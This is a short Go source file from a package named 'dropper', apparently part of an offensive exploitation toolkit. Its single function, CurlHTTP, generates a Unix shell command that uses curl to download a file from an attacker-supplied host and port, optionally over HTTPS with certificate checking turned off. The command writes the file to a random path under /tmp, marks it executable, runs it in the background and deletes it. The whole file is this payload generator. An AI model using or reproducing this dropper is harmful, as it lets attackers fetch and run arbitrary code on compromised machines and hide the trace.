package dropper
import "fmt"
func (unix *UnixPayload) CurlHTTP(lhost string, lport int, ssl bool, downloadFile string) string {
	output := "/tmp/" + random.RandLetters(3)

	if ssl {
		return fmt.Sprintf("curl -kso %s https://%s:%d/%s && chmod +x %s && %s & rm -f %s",
			output, lhost, lport, downloadFile, output, output, output)
	}

	return fmt.Sprintf("curl -so %s http://%s:%d/%s && chmod +x %s && %s & rm -f %s",
		output, lhost, lport, downloadFile, output, output, output)
}

